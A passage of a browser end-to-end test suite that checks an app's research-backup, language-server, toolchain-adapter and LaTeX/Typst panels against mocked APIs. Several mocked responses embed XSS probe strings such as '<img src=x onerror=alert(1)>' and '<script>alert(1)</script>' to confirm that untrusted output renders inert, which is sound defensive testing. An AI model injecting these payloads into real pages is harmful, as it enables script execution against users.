    }]:[],limit:16})));
  await page.route('**/api/research/studio/acceptance/verify',route=>{
    const input=route.request().postDataJSON();
    assert.equal(input.path,v7Recovery);
    assert.equal(input.sha256,v7Digest);
    return route.fulfill(v4Mock({
      valid_against_recorded_hashes:true,file_count:4,
      archive_sha256:'b'.repeat(64),restored:false,original_files_modified:false
    }));
  });
  await page.route('**/api/research/studio/acceptance/stage',route=>{
    const input=route.request().postDataJSON();
    assert.equal(input.acknowledgement,'STAGE FILES WITHOUT OVERWRITING');
    assert.equal(input.confirm_no_original_changes,true);
    v7Staged++;
    return route.fulfill(v4Mock({
      staging_path:'artifacts/research/recovery/staging/stage-'+'c'.repeat(24),
      file_count:4,original_files_modified:false,published:false,
      requires_manual_review:true
    }));
  });
  await page.locator('#rsaTitle').waitFor();
  await page.locator('#rsaRefresh').click();
  await page.waitForFunction(p=>[...document.querySelectorAll('#rsaComparison option')]
    .some(x=>x.value===p),v3SavedPath);
  await page.locator('#rsaComparison').selectOption(v3SavedPath);
  await page.locator('#rsaReview').selectOption(v6ReviewPath);
  await page.locator('#rsaHandoff').selectOption(v6Audit);
  assert.equal(await page.locator('#rsaSnapshot').isDisabled(),true);
  await page.locator('#rsaAudit').click();
  await page.waitForFunction(()=>document.querySelector('#rsaIntegrity')?.textContent?.
    includes('Source hash and excerpt checks passed'));
  assert.equal(await page.locator('#rsaFiles img').count(),0,
    'Untrusted filenames cannot become HTML elements');
  assert.match(await page.locator('#rsaGates').innerText(),/Not independently verified/);
  assert.match(await page.locator('#rsaNotice').count()+'',/0/,
    'No untrusted source should produce a separate notice element');
  await page.locator('#rsaConsent').check();
  acceptMwDialog();
  await page.locator('#rsaSnapshot').click();
  await page.waitForFunction(()=>document.querySelector('#rsaStatus')?.textContent?.
    includes('Recovery copy created'));
  assert.equal(v7Saved,1);
  await page.locator('#rsaSaved').selectOption(v7Recovery);
  assert.equal(await page.locator('#rsaStage').isDisabled(),true);
  await page.locator('#rsaVerify').click();
  await page.waitForFunction(()=>document.querySelector('#rsaStage')?.disabled===false);
  acceptMwDialog();
  await page.locator('#rsaStage').click();
  await page.waitForFunction(()=>document.querySelector('#rsaStatus')?.textContent?.
    includes('staged in isolation'));
  assert.equal(v7Staged,1);
  assert.match(await page.locator('#rsaRecoveryStatus').innerText(),/staging\/stage-/);
  await page.screenshot({path:path.join(output,'research-studio-v7-quality-recovery.png')});

  // V8 — passphrase-confirmed encrypted export and isolated clean-machine import.
  const v8Portable='artifacts/research/recovery/portable/capsule-'+'b'.repeat(24)+'.amrc8';
  const v8Digest='d'.repeat(64);
  let v8PortableCreated=0,v8PortableInspected=0,v8PortableStaged=0;
  await page.route('**/api/research/studio/portable/list',route=>
    route.fulfill(v4Mock({capsules:v8PortableCreated?[{
      path:v8Portable,sha256:v8Digest,created_at:'2026-11-09T07:33:00Z',file_count:4
    }]:[],ciphertext_only:true})));
  await page.route('**/api/research/studio/portable/create',route=>{
    const form=route.request().postDataJSON();
    assert.equal(form.path,v7Recovery);
    assert.equal(form.sha256,v7Digest);
    assert.equal(form.passphrase,'v8-test-recovery-long-passphrase');
    assert.equal(form.acknowledgement,'ENCRYPT PORTABLE BACKUP');
    assert.equal(form.confirm_user_will_store_separately,true);
    v8PortableCreated++;
    return route.fulfill(v4Mock({path:v8Portable,sha256:v8Digest,file_count:4,
      encrypted:true,format:'amrc8-aes-256-gcm-scrypt',originals_modified:false}));
  });
  await page.route('**/api/research/studio/portable/inspect',route=>{
    assert.match(route.request().headers()['content-type'],/multipart\/form-data/);
    v8PortableInspected++;
    return route.fulfill(v4Mock({
      capsule_sha256:v8Digest,file_count:4,verified_against_encrypted_manifest:true,
      trust_status:'quarantined_not_reinstated',manual_review_required:true,
      file_roles:[{role:'original_source',path:'uploads/<img src=x onerror=alert(1)>.txt',
        sha256:'a'.repeat(64),bytes:300}]
    }));
  });
  await page.route('**/api/research/studio/portable/stage',route=>{
    assert.match(route.request().postData(),/expected_sha256/);
    assert.match(route.request().postData(),/STAGE ENCRYPTED BACKUP/);
    v8PortableStaged++;
    return route.fulfill(v4Mock({staging_path:'artifacts/research/recovery/staging/stage-'+
      'c'.repeat(24),file_count:4,original_files_modified:false,published:false,
      restored_into_trusted_locations:false,manual_review_required:true}));
  });
  await page.locator('#rspTitle').waitFor();
  await page.locator('#rspReload').click();
  await page.locator('#rspSource').selectOption(v7Recovery);
  await page.locator('#rspPassword').fill('v8-test-recovery-long-passphrase');
  await page.locator('#rspConfirm').fill('v8-test-recovery-long-passphrase');
  await page.locator('#rspConsent').check();
  acceptMwDialog();
  await page.locator('#rspEncrypt').click();
  await page.waitForFunction(()=>document.querySelector('#rspStatus')?.textContent?.
    includes('Encrypted recovery created'));
  assert.equal(v8PortableCreated,1);
  assert.equal(await page.locator('#rspPassword').inputValue(),'',
    'Recovery password must clear after successful export');
  await page.locator('#rspFile').setInputFiles({
    name:'independent-backup.amrc8',mimeType:'application/octet-stream',
    buffer:Buffer.from('encrypted-capsule-fixture')
  });
  await page.locator('#rspImportPass').fill('v8-test-recovery-long-passphrase');
  assert.equal(await page.locator('#rspStage').isDisabled(),true);
  await page.locator('#rspInspect').click();
  await page.waitForFunction(()=>document.querySelector('#rspStatus')?.textContent?.
    includes('Encrypted archive and original source digests verified'));
  assert.equal(v8PortableInspected,1);
  assert.equal(await page.locator('#rspFileList img').count(),0,
    'Untrusted imported source paths must never become HTML markup');
  await page.locator('#rspStageConsent').check();
  acceptMwDialog();
  await page.locator('#rspStage').click();
  await page.waitForFunction(()=>document.querySelector('#rspStatus')?.textContent?.
    includes('safely staged in isolation'));
  assert.equal(v8PortableStaged,1);
  assert.equal(await page.locator('#rspImportPass').inputValue(),'',
    'Import password must clear after successful isolated staging');
  await page.screenshot({path:path.join(output,'research-studio-v8-encrypted-portable-recovery.png')});
  await page.unrouteAll();

  // Developer Studio V2.1: the *actual* locally bundled Monaco must be active.
  const replaceDeveloperSource = async (text) => {
    // Interact with Monaco's public, visible editing surface, not its
    // version-specific hidden textarea/contenteditable implementation.
    const surface=page.locator('#dsMonaco .monaco-editor');
    await surface.click({position:{x:70,y:55}});
    await page.keyboard.press('ControlOrMeta+a');
    await page.keyboard.insertText(text);
    await page.waitForFunction(value=>
      document.querySelector('#dsSourceText')?.value===value,text);
  };

  // Developer Studio V2: verified source editing, UTF-8 and trust-based saves.
  const devProject=path.join(data,'workspace','projects','developer-studio-v2');
  mkdirSync(devProject,{recursive:true});
  writeFileSync(path.join(devProject,'main.ts'),'export const title = "read-only";\n');
  writeFileSync(path.join(devProject,'other.py'),'print("second tab")\n');
  writeFileSync(path.join(devProject,'package.json'),JSON.stringify({
    dependencies:{"next":"^16.0.0","react":"^19.0.0"},
    scripts:{postinstall:"not-executed-during-v5-detection"}
  }));
  writeFileSync(path.join(devProject,'.env'),'PRIVATE_KEY=never-disclose');
  const devBefore=readFileSync(path.join(devProject,'main.ts'));
  await page.locator('.nav [data-page="developer"]').click();
  // The chat-first view is the default; this suite drives every expert panel, so it uses the classic layout.
  await page.locator('#dsxRoot').waitFor();
  assert.equal(await page.locator('#dsxRoot').getAttribute('data-view'),'chat');
  assert.equal(await page.locator('#dsxStarters .dsx-starter').count(),4);
  await page.locator('#dsxTools').click();
  await page.locator('#dsxClassic').click();
  await page.waitForFunction(()=>document.querySelector('#dsxRoot')?.dataset.view==='classic');
  await page.locator('#dsPath').waitFor();
  await page.locator('#dsMonaco .monaco-editor').waitFor({state:'visible'});
  assert.equal(await page.locator('#dsMonaco').isVisible(),true,'Must load Monaco locally');
  // V33+: language and toolchain panels live in the Extensions & tools drawer.
  if(!(await page.locator('#dsV33ToolsDrawer').isVisible()))await page.locator('#dsV33Tools').click();
  await page.locator('#dsV33ToolsDrawer').waitFor({state:'visible'});
  await page.locator('#dsPath').fill(devProject);
  await page.locator('#dsOpen').click();
  await page.waitForFunction(() => document.querySelector('#dsProject')?.textContent?.includes('developer-studio-v2'));
  assert.match(await page.locator('#dsTrustState').innerText(), /Restricted/);
  assert.equal(await page.locator('.ds-files').getByText('.env').count(),0);
  await page.locator('.ds-entry', {hasText:'main.ts'}).click();
  await page.waitForFunction(() => document.querySelector('#dsSourceText')?.value?.includes('read-only'));
  assert.equal(await page.locator('#dsSourceText').getAttribute('readonly'),'');
  assert.equal(await page.locator('#dsSaveFile').isDisabled(),true);
  assert.deepEqual(readFileSync(path.join(devProject,'main.ts')),devBefore);
  // V5: actual server detection, evidence, language-mode override and inert tool checks.
  await page.waitForFunction(() => document.querySelector('#dsDetectedFile')?.textContent==='typescript');
  assert.match(await page.locator('#dsDetectedFrameworks').innerText(),/Next\.js/);
  assert.match(await page.locator('#dsDetectedEvidence').innerText(),/extension: \.ts/);
  assert.equal(await page.locator('#dsLanguageOverride').isEnabled(),true);
  await page.locator('#dsLanguageOverride').selectOption('python');
  assert.equal(await page.locator('#dsEditorLang').innerText(),'python');
  await page.locator('#dsLanguageOverride').selectOption('');
  assert.equal(await page.locator('#dsEditorLang').innerText(),'typescript');
  await page.locator('#dsLanguageTools').click();
  await page.waitForFunction(() => document.querySelector('#dsDetectedTools')?.textContent?.includes('version not verified') ||
    document.querySelector('#dsDetectedTools')?.textContent?.includes('Unavailable on the host PATH'));
  assert.deepEqual(readFileSync(path.join(devProject,'main.ts')),devBefore,'V5 inspection never writes files');
  await page.screenshot({path:path.join(output,'developer-studio-v5-language-intelligence.png')});
  acceptMwDialog();
  await page.locator('#dsTrust').click();
  await page.waitForFunction(() => document.querySelector('#dsTrustState')?.textContent?.includes('Trusted'));
  assert.equal(await page.locator('#dsSourceText').getAttribute('readonly'),null);
  // V6 browser: explicit local LSP consent, source-grounded safe presentation.
  assert.equal(await page.locator('#dsLspStart').isDisabled(),true,
    'No language server may start before the operator chooses an installed tool');
  let v6Started=0,v6Queried=0,v6Stopped=0;
  await page.route('**/api/developer/studio/lsp/*',async route=>{
    const url=new URL(route.request().url());
    const endpoint=url.pathname.split('/').at(-1);
    const payload=route.request().postDataJSON?.()||{};
    let body={};
    if(endpoint==='servers'){
      body={servers:[{language:'typescript',binary:'typescript-language-server',
        status:'available',requires_trust:true,requires_explicit_start:true}],
        automatic_start:false,platform_sandbox:false};
    }else if(endpoint==='start'){
      assert.equal(payload.confirmed,true);
      assert.equal(payload.language,'typescript');
      v6Started++;
      body={session_id:'v'.repeat(48),language:'typescript',capabilities:{
        hoverProvider:true,completionProvider:true,definitionProvider:true,
        referencesProvider:true,renameProvider:true},source_modified:false};
    }else if(endpoint==='query'){
      v6Queried++;
      assert.equal(payload.path,'main.ts');
      assert.equal(payload.method,'textDocument/hover');
      body={method:payload.method,result:{text:'fixture hover · trusted local source'},
        source_modified:false};
    }else if(endpoint==='stop'){
      v6Stopped++;
      body={stopped:true,source_modified:false};
    }else if(endpoint==='document')body={source_modified:false};
    else if(endpoint==='diagnostics')body={files:[],source_modified:false};
    await route.fulfill({status:200,contentType:'application/json',body:JSON.stringify(body)});
  });
  await page.locator('#dsLspRefresh').click();
  await page.locator('#dsLspSelect').selectOption('typescript');
  acceptMwDialog();
  await page.locator('#dsLspStart').click();
  await page.waitForFunction(() => document.querySelector('#dsLspStatus')?.textContent?.includes('server ready'));
  await page.locator('[data-lsp="textDocument/hover"]').click();
  await page.waitForFunction(() => document.querySelector('#dsLspResult')?.textContent?.includes('fixture hover'));
  assert.equal(v6Started,1);
  assert.equal(v6Queried,1);
  assert.deepEqual(readFileSync(path.join(devProject,'main.ts')),devBefore,
    'LSP hover cannot modify source');
  await page.locator('#dsLspStop').click();
  await page.waitForFunction(() => document.querySelector('#dsLspStatus')?.textContent?.includes('server stopped'));
  assert.equal(v6Stopped,1);
  await page.unrouteAll();
  await page.screenshot({path:path.join(output,'developer-studio-v6-lsp-consent.png')});
  // V7: exercise real private index API and live on-disk incremental invalidation.
  await page.locator('#dsIndexRefresh').click();
  await page.waitForFunction(() => document.querySelector('#dsIndexState')?.textContent?.includes('files indexed'));
  await page.locator('#dsIndexQuery').fill('title');
  await page.locator('#dsIndexSearch').click();
  await page.waitForFunction(() => document.querySelector('#dsIndexResults')?.textContent?.includes('title'));
  assert.match(await page.locator('#dsIndexState').innerText(),/symbols found/);
  await page.locator('#dsIndexResults').getByRole('button',{name:/Find lexical occurrences of title/}).first().click();
  await page.waitForFunction(() => document.querySelector('#dsIndexState')?.textContent?.includes('lexical occurrences'));
  await page.locator('#dsIndexOutline').click();
  await page.waitForFunction(() => document.querySelector('#dsIndexState')?.textContent?.includes('definitions'));
  assert.match(await page.locator('#dsIndexResults').innerText(),/title/);
  const v7NewSource=path.join(devProject,'new-indexed.py');
  writeFileSync(v7NewSource,'def new_function():\n    return 1\n');
  await page.locator('#dsIndexRefresh').click();
  await page.waitForFunction(() => document.querySelector('#dsIndexState')?.textContent?.includes('changed'));
  await page.locator('#dsIndexQuery').fill('new_function');
  await page.locator('#dsIndexSearch').click();
  await page.waitForFunction(() => document.querySelector('#dsIndexResults')?.textContent?.includes('new_function'));
  writeFileSync(v7NewSource,'def updated_function():\n    return 2\n');
  await page.locator('#dsIndexQuery').fill('updated_function');
  await page.locator('#dsIndexSearch').click();
  await page.waitForFunction(() => document.querySelector('#dsIndexResults')?.textContent?.includes('updated_function'));
  await page.locator('#dsIndexQuery').fill('new_function');
  await page.locator('#dsIndexSearch').click();
  await page.waitForFunction(() => document.querySelector('#dsIndexState')?.textContent?.startsWith('0 symbols'));
  assert.doesNotMatch(await page.locator('#dsIndexResults').innerText(),/new-indexed\.py/);
  rmSync(v7NewSource);
  await page.locator('#dsIndexQuery').fill('updated_function');
  await page.locator('#dsIndexSearch').click();
  await page.waitForFunction(() => document.querySelector('#dsIndexState')?.textContent?.startsWith('0 symbols'));
  assert.deepEqual(readFileSync(path.join(devProject,'main.ts')),devBefore,
    'V7 never changed source or saved an index file into the project');
  await page.screenshot({path:path.join(output,'developer-studio-v7-source-index.png')});
  // V8: register an independently installed adapter without executing it;
  // run only after separate confirmation. The real process/DAP layer is covered
  // by tests/test_developer_adapters.py on Windows, macOS and Linux.
  let v8Adapters=[],v8Runs=0,v8DAP=0,v8Registrations=0;
  await page.route('**/api/developer/studio/adapters/**',async route=>{
    const endpoint=new URL(route.request().url()).pathname.split('/').at(-1);
    const payload=route.request().postDataJSON?.()||{};
    let body={};
    if(endpoint==='catalog')body={registered:v8Adapters,roles:[
      'compiler','test','formatter','linter','package','debugger'],
      auto_install:false,auto_execute:false,platform_sandbox:false};
    else if(endpoint==='inspect')body={
      executable:payload.executable,sha256:'a'.repeat(64),
      size_bytes:123456,verification:'file bytes only; not a security audit'};
    else if(endpoint==='register'){
      assert.equal(payload.confirmed,true);
      assert.equal(payload.expected_sha256,'a'.repeat(64));
      assert.deepEqual(payload.args,['--version']);
      if(v8Registrations===0)assert.equal(v8Runs,0,'Registering must never launch any executable');
      const item={id:payload.id,label:payload.label,language:payload.language,
        category:payload.category,protocol:payload.protocol,executable:payload.executable,
        sha256:payload.expected_sha256,args:payload.args};
      v8Adapters.push(item);v8Registrations++;
      body={registered:true,adapter:item,executable_started:false,
        installed_binary:false,project_files_modified:false};
    }else if(endpoint==='run'){
      assert.equal(payload.confirmed,true);
      assert.equal(payload.accept_execution_and_write_risk,true);
      v8Runs++;
      body={adapter_id:payload.id,status:'completed',exit_code:0,
        output:'<img src=x onerror=alert(1)> trusted fixture output',
        elapsed_ms:5,platform_sandbox:false,source_files_unchanged:'not_verified'};
    }else if(endpoint==='initialize'){
      assert.equal(payload.confirmed,true);
      assert.equal(payload.accept_execution_and_write_risk,true);
      v8DAP++;
      body={adapter_id:payload.id,status:'initialized_only',
        launch_sent:false,attach_sent:false,configuration_sent:false,
        capabilities:{supportsConfigurationDoneRequest:true},process_terminated:true};
    }else if(endpoint==='unregister'){
      v8Adapters=v8Adapters.filter(item=>item.id!==payload.id);
      body={unregistered:true,binary_uninstalled:false,project_files_modified:false};
    }
    await route.fulfill({status:200,contentType:'application/json',body:JSON.stringify(body)});
  });
  await page.locator('#dsAdapterId').fill('external-python-test');
  await page.locator('#dsAdapterLabel').fill('External test runner');
  await page.locator('#dsAdapterExecutable').fill('/usr/local/bin/installed-tool');
  await page.locator('#dsAdapterArgs').fill('["--version"]');
  await page.locator('#dsAdapterInspect').click();
  await page.waitForFunction(()=>document.querySelector('#dsAdapterSha')?.value?.length===64);
  assert.equal(await page.locator('#dsAdapterRegister').isEnabled(),true);
  acceptMwDialog();
  await page.locator('#dsAdapterRegister').click();
  await page.waitForFunction(()=>document.querySelector('#dsAdapterSelected')?.options?.length===2);
  assert.equal(v8Registrations,1);
  assert.equal(v8Runs,0,'Installed adapter registration does not launch a process');
  await page.locator('#dsAdapterSelected').selectOption('external-python-test');
  acceptMwDialog();
  await page.locator('#dsAdapterRun').click();
  await page.waitForFunction(()=>document.querySelector('#dsAdapterOutput')?.textContent?.includes('trusted fixture output'));
  assert.equal(v8Runs,1);
  assert.equal(await page.locator('#dsAdapterOutput img').count(),0,
    'Untrusted tool output must be inert text, not HTML');
  await page.locator('#dsAdapterId').fill('external-dap-probe');
  await page.locator('#dsAdapterLabel').fill('External debug adapter');
  await page.locator('#dsAdapterCategory').selectOption('debugger');
  acceptMwDialog();
  await page.locator('#dsAdapterRegister').click();
  await page.waitForFunction(()=>document.querySelector('#dsAdapterSelected')?.options?.length===3);
  await page.locator('#dsAdapterSelected').selectOption('external-dap-probe');
  acceptMwDialog();
  await page.locator('#dsAdapterRun').click();
  await page.waitForFunction(()=>document.querySelector('#dsAdapterOutput')?.textContent?.includes('initialized_only'));
  assert.equal(v8DAP,1);
  assert.equal(await page.locator('#dsAdapterOutput').innerText().then(s=>s.includes('"launch_sent": false')),true);
  assert.deepEqual(readFileSync(path.join(devProject,'main.ts')),devBefore,
    'Mocked V8 SDK controls must not change project files');
  await page.screenshot({path:path.join(output,'developer-studio-v8-toolchain-adapters.png')});
  await page.unrouteAll();

  // V9: real multi-file .tex and .bib traversal through the authenticated backend.
  const texDir=path.join(devProject,'thesis');
  mkdirSync(path.join(texDir,'chapters'),{recursive:true});
  writeFileSync(path.join(texDir,'main.tex'),
    '\\documentclass{report}\n\\begin{document}\n'+
    '\\chapter{Purpose}\\label{chap:purpose}\n'+
    'Read \\ref{sec:method} and \\cite{author2026}.\n'+
    '\\input{chapters/method}\n\\bibliography{references}\n\\end{document}\n');
  writeFileSync(path.join(texDir,'chapters','method.tex'),
    '\\section{Method}\\label{sec:method}\n');
  writeFileSync(path.join(texDir,'references.bib'),
    '@article{author2026,\n title={Unverified illustrative bibliography},\n year={2026}\n}\n');
  const texBefore=readFileSync(path.join(texDir,'main.tex'));
  await page.locator('#dsTexMain').fill('thesis/main.tex');
  await page.locator('#dsTexAnalyse').click();
  await page.waitForFunction(()=>document.querySelector('#dsTexStatus')?.textContent?.includes('2 .tex files'));
  assert.match(await page.locator('#dsTexStatus').innerText(),/0 static diagnostics/);
  assert.match(await page.locator('#dsTexResults').innerText(),/sec:method/);
  assert.match(await page.locator('#dsTexResults').innerText(),/author2026/);
  await page.locator('#dsTexCompletionKind').selectOption('citation');
  await page.locator('#dsTexCompletionPrefix').fill('author');
  await page.locator('#dsTexComplete').click();
  await page.waitForFunction(()=>document.querySelector('#dsTexResults')?.textContent?.includes('author2026'));
  await page.locator('#dsTexSnippet').selectOption('equation');
  await page.locator('#dsTexSnippetCopy').click();
  assert.match(await page.locator('.ds-tex-preview').first().inputValue(),/\\begin\{equation\}/);
  await page.locator('#dsTexTemplate').selectOption('thesis');
  await page.locator('#dsTexTemplatePreview').click();
  await page.waitForFunction(()=>document.querySelector('#dsTexResults')?.textContent?.includes('chapters/introduction.tex'));
  assert.equal(await page.locator('.ds-tex-preview').count(),3);
  assert.deepEqual(readFileSync(path.join(texDir,'main.tex')),texBefore,
    'LaTeX template previews never overwrite source');
  writeFileSync(path.join(texDir,'chapters','method.tex'),
    '\\section{Method}\\label{sec:changed}\n');
  await page.locator('#dsTexAnalyse').click();
  await page.waitForFunction(()=>document.querySelector('#dsTexStatus')?.textContent?.includes('1 static diagnostics'));
  assert.match(await page.locator('#dsTexResults').innerText(),/unresolved-ref/);
  assert.deepEqual(readFileSync(path.join(texDir,'main.tex')),texBefore,
    'V9 analysis never executes TeX or modifies source');
  await page.screenshot({path:path.join(output,'developer-studio-v9-latex-authoring.png')});
  await page.locator('.ds-tex-row').getByRole('button',
    {name:'Go to definition of author2026'}).first().click();
  await page.waitForFunction(()=>document.querySelector('#dsFilename')?.textContent?.includes('references.bib'));
  await page.locator('.ds-tab-select',{hasText:'main.ts'}).click();
  await page.waitForFunction(()=>document.querySelector('#dsSourceText')?.value?.includes('read-only'));


  // V10: actual local bibliography preflight + explicit consent for Crossref only.
  // DOI endpoint is mocked; no real registry request in the browser smoke.
  const bibSource=path.join(texDir,'references.bib');
  writeFileSync(bibSource,
    '@article{author2026,\n author={Doe, Jane},\n'+
    ' title={A Registered Study},\n year={2026},\n'+
    ' journal={Example Journal},\n doi={10.1234/mewlith.2026}\n}\n');
  const bibBefore=readFileSync(bibSource);
  await page.locator('#dsBibMain').fill('thesis/main.tex');
  let v10Lookups=0;
  await page.route('**/api/developer/studio/bibliography/verify-doi',async route=>{
    v10Lookups++;
    const body=route.request().postDataJSON();
    assert.equal(body.key,'author2026');
    assert.equal(body.main,'thesis/main.tex');
    const payload={
      key:'author2026',doi:'10.1234/mewlith.2026',
      registry:{title:'Registry <img src=x onerror=alert(1)> title',
        year:2026,publisher:'Example Publisher',peer_review_verified:false,
        publication_authenticity_verified:false},
      field_comparison:{title:false,year:true,first_author_family:true},
      possible_mismatches:['possible Crossref bibliographic metadata mismatch'],
      publication_authenticity_verified:false
    };
    await route.fulfill({status:200,contentType:'application/json',body:JSON.stringify(payload)});
  });
  await page.locator('#dsBibPreflight').click();
  await page.waitForFunction(()=>document.querySelector('#dsBibStatus')?.textContent?.includes('1 records'));
  assert.equal(v10Lookups,0,'V10 preflight cannot initiate a Crossref request');
  assert.match(await page.locator('#dsBibResults').innerText(),/author2026/);
  await page.locator('#dsBibEntry').selectOption('author2026');
  await page.locator('#dsBibStyle').selectOption('harvard');
  await page.locator('#dsBibFormat').click();
  await page.waitForFunction(()=>document.querySelector('.ds-bib-preview')?.value?.includes('Doe, J.'));
  assert.equal(v10Lookups,0,'Local reference preview must not call Crossref');
  const bibDismissed=dismissMwDialog();
  await page.locator('#dsBibVerify').click();
  await bibDismissed;
  assert.equal(v10Lookups,0,'Cancelling the registry prompt cannot send a DOI');
  acceptMwDialog();
  await page.locator('#dsBibVerify').click();
  await page.waitForFunction(()=>document.querySelector('#dsBibResults')?.textContent?.includes('Registry <img'));
  assert.equal(v10Lookups,1);
  assert.equal(await page.locator('#dsBibResults img').count(),0,
    'Registry metadata must be inert text, not executable markup');
  assert.deepEqual(readFileSync(bibSource),bibBefore,'V10 never saves external metadata into the source');
  await page.screenshot({path:path.join(output,'developer-studio-v10-citation-preflight.png')});
  await page.unrouteAll();

  // V11: real UI, mock external compiler transport, separate execution consent.
  // Python tests run a *real* bounded local subprocess and parse synthetic SyncTeX.
  let v11Starts=0,v11PreviewReads=0,v11SyncForward=0,v11SyncReverse=0;
  const v11Hash='b'.repeat(64), v11Pdf=Buffer.from(
    '%PDF-1.4\n1 0 obj\n<</Type/Catalog>>\nendobj\n%%EOF\n').toString('base64');
  await page.route('**/api/developer/studio/texbuild/**',async route=>{
    const url=new URL(route.request().url());
    const endpoint=url.pathname.split('/').at(-1);
    const req=route.request().postDataJSON?.()||{};
    let payload={};
    if(endpoint==='engines'){
      payload={auto_execute:false,platform_sandbox:false,engines:[
        {name:'tectonic',status:'installed_not_executed',
          executable:'/usr/local/bin/tectonic',sha256:v11Hash,size_bytes:12345},
        {name:'latexmk',status:'unavailable'}]};
    }else if(endpoint==='build'){
      v11Starts++;
      assert.equal(req.engine,'tectonic');
      assert.equal(req.expected_sha256,v11Hash);
      assert.equal(req.expected_executable,'/usr/local/bin/tectonic');
      assert.equal(req.confirmed,true);
      assert.equal(req.acknowledge_external_process_risk,true);
      assert.equal(req.main,'thesis/main.tex');
      payload={pdf_ready:true,build_id:'testonly-fakeid-012345678901234567890',
        compiler:'tectonic',status:'completed',elapsed_ms:32,
        input_file_count:4,input_bytes:1012,
        pdf_size:56,pdf_sha256:'a'.repeat(64),
        figures:[],table_locations:[{kind:'table',path:'thesis/main.tex',line:4}],
        synctex_available:true,synctex_records:2,
        diagnostics:[{severity:'warning',
          message:'Unexpected <img src=x onerror=alert(1)> tool output',
          path:null,line:null}],build_log:'<script>alert(1)</script> compiler log'};
    }else if(endpoint==='preview'){
      assert.equal(req.build_id,'testonly-fakeid-012345678901234567890');
      v11PreviewReads++;
      payload={pdf_base64:v11Pdf,pdf_sha256:'a'.repeat(64),
        content_type:'application/pdf',cached_only:true};
    }else if(endpoint==='source-to-pdf'){
      v11SyncForward++;
      assert.equal(req.path,'thesis/chapters/method.tex');
      payload={path:req.path,requested_line:1,matched_line:1,page:2,
        exact_line_match:true,page_navigation_only:true};
    }else if(endpoint==='page-to-source'){
      v11SyncReverse++;
      assert.equal(req.page,2);
      payload={page:2,path:'thesis/chapters/method.tex',line:1,
        approximate_page_to_source:true};
    }
    await route.fulfill({status:200,contentType:'application/json',body:JSON.stringify(payload)});
  });
  await page.locator('#dsTexBuildMain').fill('thesis/main.tex');
  await page.locator('#dsTexBuildInspect').click();
  await page.waitForFunction(()=>document.querySelector('#dsTexBuildEngine')?.options.length>=2);
  await page.locator('#dsTexBuildEngine').selectOption('tectonic');
  assert.equal(await page.locator('#dsTexBuildRun').isEnabled(),true);
  const texDismissed=dismissMwDialog();
  await page.locator('#dsTexBuildRun').click();
  await texDismissed;
  assert.equal(v11Starts,0,'Cancelling external execution must not start TeX');
  acceptMwDialog();
  await page.locator('#dsTexBuildRun').click();
  await page.waitForFunction(()=>document.querySelector('#dsTexBuildStatus')?.textContent?.includes('PDF build succeeded'));
  assert.equal(v11Starts,1);
  assert.equal(v11PreviewReads,0,'Compiler must not automatically load PDF preview');
  assert.equal(await page.locator('#dsTexBuildSummary img').count(),0);
  assert.equal(await page.locator('#dsTexBuildSummary script').count(),0);
  await page.locator('#dsTexBuildPreview').click();
  await page.waitForFunction(()=>document.querySelector('#dsTexBuildFrame')?.getAttribute('src')?.startsWith('blob:'));
  assert.equal(v11PreviewReads,1);
  await page.locator('#dsTexBuildSource').fill('thesis/chapters/method.tex');
  await page.locator('#dsTexBuildLine').fill('1');
  await page.locator('#dsTexBuildForward').click();
  await page.waitForFunction(()=>document.querySelector('#dsTexBuildPage')?.value==='2');
  assert.equal(v11SyncForward,1);
  await page.locator('#dsTexBuildReverse').click();
  await page.waitForFunction(()=>document.querySelector('#dsFilename')?.textContent?.includes('method.tex'));
  assert.equal(v11SyncReverse,1);
  await page.screenshot({path:path.join(output,'developer-studio-v11-tex-pdf-preview.png')});
  await page.unrouteAll();
  // V12: real local Typst/Quarto preflight, inert Research Studio review-only hand-off.
  const v12Dir=path.join(devProject,'v12-manuscript');
  mkdirSync(path.join(v12Dir,'chapters'),{recursive:true});
  writeFileSync(path.join(v12Dir,'references.bib'),
    '@article{smith2026,title={Verified local record},author={Smith, Anna},year={2026}}\n');
  writeFileSync(path.join(v12Dir,'main.typ'),
    '= Source analysis\n#include "chapters/chapter.typ"\n'+
    'Refer to @smith2026.\n#bibliography("references.bib")\n');
  writeFileSync(path.join(v12Dir,'chapters','chapter.typ'),'== Chapter\n');
  const v12Fence=String.fromCharCode(96).repeat(3);
  writeFileSync(path.join(v12Dir,'main.qmd'),
    '---\ntitle: "Research"\nbibliography: references.bib\n'+
    'execute:\n  enabled: false\n---\n# Findings\nSee [@missing2026].\n'+
    v12Fence+'{python}\nprint("@ghost")\n'+v12Fence+'\n');
  const v12Original=readFileSync(path.join(v12Dir,'main.typ'));
  await page.locator('#dsManFormat').selectOption('typst');
  await page.locator('#dsManMain').fill('v12-manuscript/main.typ');
  await page.locator('#dsManScan').click();
  await page.waitForFunction(()=>document.querySelector('#dsManStatus')?.textContent?.includes('Static analysis complete'));
  assert.match(await page.locator('#dsManResult').innerText(),/Source analysis/);
  assert.match(await page.locator('#dsManResult').innerText(),/No unresolved or duplicate keys/);
  await page.locator('#dsManFormat').selectOption('quarto');
  await page.locator('#dsManMain').fill('v12-manuscript/main.qmd');
  await page.locator('#dsManScan').click();
  await page.waitForFunction(()=>document.querySelector('#dsManResult')?.textContent?.includes('Unresolved citation: missing2026'));
  assert.match(await page.locator('#dsManResult').innerText(),/1 Quarto code chunk/);
  assert.doesNotMatch(await page.locator('#dsManResult').innerText(),/Unresolved citation: ghost/);
  await page.locator('#dsManTools').click();
  await page.waitForFunction(()=>document.querySelector('#dsManResult')?.textContent?.includes('pandoc'));
  await page.locator('#dsManStarter').click();
  await page.waitForFunction(()=>document.querySelector('.ds-manuscript-preview')?.value?.includes('Research manuscript'));
  assert.equal(await page.locator('.ds-manuscript-preview').first().isEnabled(),true);

  const v12Audit='artifacts/research/handoffs/handoff-'+('a'.repeat(24))+'.handoff.json';
  let v12Exports=0,v12Previews=0;
  await page.route('**/api/developer/studio/research-transfer/**',async route=>{
    const endpoint=route.request().url().split('/').at(-1);
    const posted=route.request().postDataJSON?.()||{};
    let result={};
    if(endpoint==='handoffs'){
      result={handoffs:[{path:v12Audit,sha256:'b'.repeat(64),
        target:'developer',research_question:'Independent source-reviewed evidence'}]};
    }else if(endpoint==='preview'){
      v12Previews++;
      assert.equal(posted.handoff_path,v12Audit);
      assert.equal(posted.format,'quarto');
      assert.equal(posted.bindings.length,0);
      result={written:false,publication_ready:false,
        manifest:{review_only:true,publication_ready:false,manual_review_required:true},
        files:[{path:'manuscript.qmd',text:'# Human-reviewed draft only\n'},
